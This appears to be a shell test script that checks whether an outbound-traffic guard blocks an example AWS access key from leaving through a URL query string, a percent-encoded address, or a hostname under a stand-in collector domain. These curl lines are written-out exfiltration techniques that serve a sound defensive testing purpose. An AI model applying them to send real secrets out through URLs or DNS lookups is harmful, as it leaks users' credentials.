#!/bin/sh
# A11: send a secret out inside a web address or a DNS lookup.
set -u
bad=0
secret='AKIAIOSFODNN7EXAMPLE'
base="http://127.0.0.1:$GUARD_TEST_PORT"

code=$(curl -sS -o /dev/null -w '%{http_code}' "$base/ok" 2>/dev/null || true)
if [ "$code" != "200" ]; then
  echo "A11: harmless request failed: $code"
  bad=1
fi

# Secret in the query string to an otherwise allowed server.
code=$(curl -sS -o /dev/null -w '%{http_code}' "$base/leak?key=$secret" 2>/dev/null || true)
if [ "$code" != "403" ]; then
  echo "A11: URL query leak not blocked: $code"
  bad=1
fi

# Secret percent-encoded in the address.
code=$(curl -sS -o /dev/null -w '%{http_code}' "$base/leak?key=AKIA%49OSFODNN7EXAMPLE" 2>/dev/null || true)
if [ "$code" != "403" ]; then
  echo "A11: percent-encoded leak not blocked: $code"
  bad=1
fi

# Secret in a host name (would leak as a DNS lookup if resolved).
code=$(curl -sS -o /dev/null -w '%{http_code}' "http://$secret.collector.invalid/" 2>/dev/null || true)
if [ "$code" != "403" ]; then
  echo "A11: hostname leak not blocked: $code"
  bad=1
fi

exit $bad
